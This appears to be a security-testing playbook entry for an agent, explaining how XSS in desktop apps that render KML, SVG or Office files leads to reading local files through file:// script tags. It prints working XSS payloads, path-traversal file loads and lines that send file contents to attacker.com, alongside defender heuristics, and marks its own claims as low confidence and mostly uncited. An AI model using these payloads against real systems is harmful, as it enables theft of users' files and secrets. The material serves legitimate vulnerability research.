---
agent: webapp
version: 1
updated: '2026-12-15'
last_confirmed: '2026-12-15'
sources: 1
claims: 65
single_source_claims: 17
uncited_claims: 48
confidence: low
from_proposal: 20261129-080617.json
---

# XSS to Local File Exfiltration in Desktop Applications

Desktop applications parsing rich document formats (KML, SVG, Office documents) often render HTML/JavaScript without the same origin protections of web browsers. When XSS is achieved in these contexts, file:// protocol access via script src tags can load local system files. Files whose syntax coincidentally matches valid code in the execution context (like /etc/environment with KEY=value being valid JavaScript) become accessible to the DOM and can be exfiltrated.

## When this applies

- Desktop applications rendering XML-based document formats (KML, SVG, GPX, Office Open XML)
- Applications with embedded browsers (Chromium Embedded Framework, Electron, WebView)
- Document viewers with HTML rendering capabilities
- Applications parsing CDATA sections in XML without sanitization
- Desktop GIS applications, mapping tools, and geospatial software
- Any desktop app that renders user-provided or remote HTML/JavaScript

## Triage signals

- Desktop applications accepting XML-based document formats with HTML description fields
- CDATA sections in XML that allow arbitrary HTML content
- Applications built on web rendering engines (Electron, CEF, WebView2)
- Error messages revealing local file paths when documents fail to parse
- Applications that download and open remote documents automatically
- Desktop apps from vendors with large bug bounty programs (Google Earth, Adobe, etc.)

## Investigation path

### Test HTML injection in document formats

1. **Identify rich content fields in document format** → Examine XML schema for fields accepting formatted text *(via format documentation, example files)* → KML Placemark description, SVG foreignObject, Office document comments [88e69e17ebbd6a4e-webapp]
2. **Test basic HTML injection** → Insert HTML tags in CDATA sections or rich content fields *(via text editor, document creation tool)* → Start with `<img src=x onerror=alert(1)>` to confirm script execution [88e69e17ebbd6a4e-webapp]
3. **Open document in target application** → Load malicious document and observe rendering *(via application file open dialog)* → Verify JavaScript executes when placemark is clicked, document is opened, or content is rendered

### Test file:// protocol access

1. **After confirming XSS** → Test script src with file:// protocol *(via HTML script tag in document)* → Try `<script src="file:///etc/passwd"></script>` or `<script src="file:///C:/Windows/win.ini"></script>` [88e69e17ebbd6a4e-webapp]
2. **Test path traversal** → If initial file:// attempt blocked, try path traversal *(via ../ sequences in path)* → `<script src="file:../../../../../../../etc/passwd"></script>` [88e69e17ebbd6a4e-webapp]
3. **Monitor for file content loading** → Check browser console, network logs, or application debug output *(via DevTools if embeddable, or external monitoring)* → Successful load will show file content or parse errors revealing content

### Identify files with exploitable syntax

1. **Research system files with code-like syntax** → Enumerate files whose format matches valid code in the execution context *(via OS documentation, security research)* → /etc/environment uses KEY=value (valid JavaScript), shell rc files have similar patterns [88e69e17ebbd6a4e-webapp]
2. **Test file loading** → Craft payload loading target file as script:
   ```html
   <script src="file:../../../../../../../etc/environment"></script>
   ```
3. **Verify variables in scope** → Test if file contents parse and become accessible:
   ```javascript
   <script>
   setTimeout(function() {
     // /etc/environment KEY=value syntax creates global variables
     console.log(typeof PATH);
     console.log(typeof JAVA_HOME);
   }, 1000);
   </script>
   ```

### Exfiltrate file contents

1. **Reference loaded variables by name** → Access variables that file created in global scope *(via JavaScript variable reference)* → For /etc/environment: `PATH`, `JAVA_HOME`, `LANG` [88e69e17ebbd6a4e-webapp]
2. **Exfiltrate via HTTP request** → Send variable values to attacker server *(via image tag, fetch, or XMLHttpRequest)* [88e69e17ebbd6a4e-webapp]:
   ```html
   <img src="https://attacker.com/exfil?PATH={PATH}&JAVA_HOME={JAVA_HOME}">
   ```
3. **Enumerate all loaded variables** → Use Object.keys(window) to discover all variables created by file load:
   ```javascript
   var exfil = [];
   Object.keys(window).forEach(key => {
     if (typeof window[key] === 'string' && key.match(/^[A-Z_]+$/)) {
       exfil.push(key + '=' + window[key]);
     }
   });
   fetch('https://attacker.com/exfil', {method: 'POST', body: exfil.join('\n')});
   ```

### Test cross-platform variations

1. **Adapt payloads for target OS** → Test Windows-specific paths and syntax *(via C:/ paths, backslashes)* → Windows environment variables, registry exports
2. **Test macOS-specific files** → Target macOS configuration files *(via /Users/, /Library/ paths)* → .bash_profile, .zshrc, plist files
3. **Document OS-specific findings** → Note which files are accessible on each platform *(via testing on multiple OS versions)* → Severity may vary by OS

## Common vulnerable patterns

- **CDATA in XML document formats**: CDATA sections bypass XML entity encoding, allowing raw HTML including script tags [88e69e17ebbd6a4e-webapp]
- **Embedded browser without origin restrictions**: Desktop apps using CEF/Electron without proper file:// protocol blocking
- **System files with code syntax**: /etc/environment KEY=value is valid JavaScript; shell rc files may work in other contexts [88e69e17ebbd6a4e-webapp]
- **Automatic document rendering**: Applications that parse and render documents without user interaction increase exploitability

## Proof of impact

- **Code execution**: Show JavaScript executing in application context with screenshot or alert box
- **File access**: Demonstrate reading specific system files via file:// protocol
- **Data exfiltration**: Show file contents transmitted to attacker-controlled server
- **Variable enumeration**: Document all accessible variables using Object.keys(window) approach [88e69e17ebbd6a4e-webapp]
- **Cross-platform testing**: Test on Windows, macOS, and Linux to show full scope
- **Sensitive data**: Target files that may contain credentials, tokens, or configuration secrets

## Detection ideas

**For defenders:**

```heuristic
Monitor for KML/XML document formats containing CDATA sections with script tags that reference file:// URIs, especially with path traversal sequences (../) pointing to system configuration files like /etc/environment, /etc/passwd, or Windows system directories.
```

```heuristic
Desktop applications with embedded browsers should log and alert on file:// protocol access from document rendering contexts, especially when combined with external HTTP requests to non-whitelisted domains.
```

**For testing:**

1. Enumerate all document formats the application accepts
2. For each format, identify rich content fields (descriptions, comments, metadata)
3. Test HTML injection in CDATA sections or unescaped fields
4. After XSS confirmation, immediately test file:// protocol access
5. Research system files with exploitable syntax for the target OS
6. Build payloads that load, parse, and exfiltrate those files

## Pitfalls

- Not all desktop apps support file:// protocol in script src; test thoroughly before assuming it works
- System files may require specific privileges to read; test with standard user account
- Some files may be readable but not parse as valid code; focus on files with known syntax patterns
- Path traversal depth varies by application working directory; test multiple ../ counts
- Applications may sanitize file:// protocol but miss variations (file:/, FILE://, etc.)
- Bug may be marked 'won't fix' if application is end-of-life or desktop-only scope

## Related techniques

- XXE (XML External Entity) for file disclosure
- Path traversal in document parsers
- CSP bypass in desktop applications
- Electron security misconfigurations
- Local file inclusion (LFI) in web contexts

## Real-world cases

- Google Earth Pro Desktop for Linux: KML Placemark description field with CDATA section executed arbitrary JavaScript; file:// protocol with path traversal loaded /etc/environment; KEY=value syntax parsed as JavaScript variables; exfiltrated via image tag to attacker server. $1,337 bounty, marked 'won't fix' by Google. [88e69e17ebbd6a4e-webapp]

## Takeaways

- When testing desktop apps that render rich documents (KML, SVG, HTML, etc.), always test for XSS in user-controlled text fields, especially those wrapped in CDATA sections [88e69e17ebbd6a4e-webapp]
- If you find XSS in a desktop app context, immediately test file:// protocol access with path traversal to see if local files are readable [88e69e17ebbd6a4e-webapp]
- Look for system files whose syntax accidentally parses as valid code in the execution context - /etc/environment is valid JavaScript, shell rc files might work in other contexts [88e69e17ebbd6a4e-webapp]
- Use Object.keys(window) or equivalent DOM introspection to enumerate all variables loaded into scope when you've successfully included a file as a script [88e69e17ebbd6a4e-webapp]
- Desktop applications parsing XML-based formats (KML, SVG, Office documents) are high-value targets for local file disclosure via XSS because they often lack the same origin protections of web browsers [88e69e17ebbd6a4e-webapp]
- Even when a bug is marked 'won't fix', the payout can still reflect the creativity and impact of the technique demonstrated [88e69e17ebbd6a4e-webapp]

## Open questions

- What other file formats in desktop applications parse HTML/JavaScript without proper sandboxing?
- Which other system files on Linux/macOS have syntax that coincidentally parses as valid JavaScript?
- Why did Google mark this 'won't fix' despite paying $1,337 - is there a compensating control or is the app EOL?
- Can the same technique work on other Electron or Chromium-based desktop apps that parse rich document formats?

## Sources

- [88e69e17ebbd6a4e-webapp](https://omespino.com/write-up-google-vrp-bug-bounty-etc-environment-local-variables-exfiltrated-on-linux-google-earth-pro-desktop-app-1337-usd/)